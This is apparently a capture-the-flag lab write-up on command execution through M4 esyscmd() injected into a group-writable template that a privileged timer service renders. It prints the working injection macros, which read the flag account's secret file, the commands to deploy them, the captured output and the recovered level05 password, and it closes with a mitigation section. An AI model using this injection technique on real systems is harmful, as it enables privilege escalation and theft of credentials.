# level04 — Command execution through M4 `esyscmd()` in a group-writable template

## 1. Summary

| | |
|---|---|
| **Target** | `/opt/snowcrash/level04/babel.sh`, driven by `babel.service`/`babel.timer` |
| **Entry point** | `/var/lib/babel/templates/template.m4` (group-writable) |
| **Class** | Template injection — macro expansion executes shell commands |
| **Executed as** | `uid=2004(flag04)` |
| **Credential recovered** | `ne2searoevaevoem4ov4ar8ap` (password for `level05`) |

The level04 README hint is:

```
In the beginning was the Word.
```

## 2. The service

```ini
# /etc/systemd/system/babel.service
[Service]
Type=oneshot
User=flag04
ExecStart=/opt/snowcrash/level04/babel.sh
StandardOutput=journal
StandardError=journal

# /etc/systemd/system/babel.timer
[Timer]
OnBootSec=10s
OnUnitActiveSec=30s
AccuracySec=1s
```

The generator runs as **`flag04`** every 30 seconds. `babel.sh` is a plain
shell script that:

1. takes an `flock` on `/tmp/babel.lock`;
2. copies the previous `output.conf` to `output.conf.bak`;
3. runs `m4 "${TEMPLATE_DIR}/template.m4" > "${OUTPUT_CONF}"`;
4. validates that the output contains `^worker_processes` and at least five
   lines, restoring the backup otherwise;
5. records a sha256 of the result in `output.conf.sha256`.

The template is an nginx-style configuration with M4 macros
(`define`, `ifelse`, `IF_ENABLED`).

## 3. Why the template is attacker-controlled

```
drwxrwxr-x  root babel  /var/lib/babel/templates
-rw-rw-r--  root babel  /var/lib/babel/templates/template.m4
-rw-r--r--  flag04 flag04 /var/lib/babel/output.conf   (produced by the service)
```

Both the directory and the template are **group-writable** by `babel`, and
`level04` is in that group:

```
uid=1005(level04) gid=1007(level04) groups=1007(level04),987(babel),1001(levelgroup)
```

## 4. The vulnerability

GNU M4 exposes `esyscmd(command)`: during macro expansion, the command is
executed through `/bin/sh` and **its standard output replaces the macro
call** in the generated document. Because `babel.sh` renders the template with
`m4` while running as `flag04`, any `esyscmd()` in the template runs as
`flag04` and its output is written into `output.conf` — a file the attacker can
then read.

The validation guards of `babel.sh` do not help: the injected command runs
*during* the m4 pass, before the `worker_processes` and line-count checks are
evaluated, and the legitimate template body remains in the output, so both
checks pass.

## 5. The exploit

`resources/exploit.m4` is appended to the shared template:

```m4
dnl ---- exploit test ----
define(`EVIL_TEST', `esyscmd(`id > /tmp/babel_test.txt 2>&1')')dnl
EVIL_TEST

dnl ---- exploit flag ----
define(`EVIL_FLAG', `esyscmd(`cat /home/flag04/.flag > /tmp/flag04.txt 2>&1; id > /tmp/flag04_id.txt 2>&1; ls -la /home/flag04/ > /tmp/flag04_ls.txt 2>&1')')dnl
EVIL_FLAG
```

Deployment and collection:

```bash
cat exploit.m4 >> /var/lib/babel/templates/template.m4
sleep 30                      # wait for babel.timer
cat /var/lib/babel/output.conf  # the flag is emitted inside the config
cat /tmp/flag04.txt             # and written to /tmp as well
```

The flag appears twice: as text spliced into `output.conf` by `esyscmd()` and
in `/tmp/flag04.txt`.

## 6. Proof of execution

Inside the generated configuration, after the closing brace of the `http`
block, the macro expansion emitted:

```
uid=2004(flag04) gid=2004(flag04) groups=2004(flag04),1002(flaggroup)
ne2searoevaevoem4ov4ar8ap
```

Verification: accepted as the SSH password for `level05`.

## 7. Root cause and mitigation

- **Root cause:** a privileged generator renders a template from a directory
  writable by unprivileged users, using an engine that can execute shell
  commands (`m4`'s `esyscmd`/`syscmd`).
- **Mitigation:** keep templates owned by the generating service and outside
  group-writable paths; render M4 with the unsafe built-ins disabled
  (`m4 -D --` is not sufficient — prefer a renderer without shell built-ins, or
  a sandboxed process); treat the template directory as code, not data, and
  protect it like a binary; run the generator in a container with no access to
  the flag account's home.
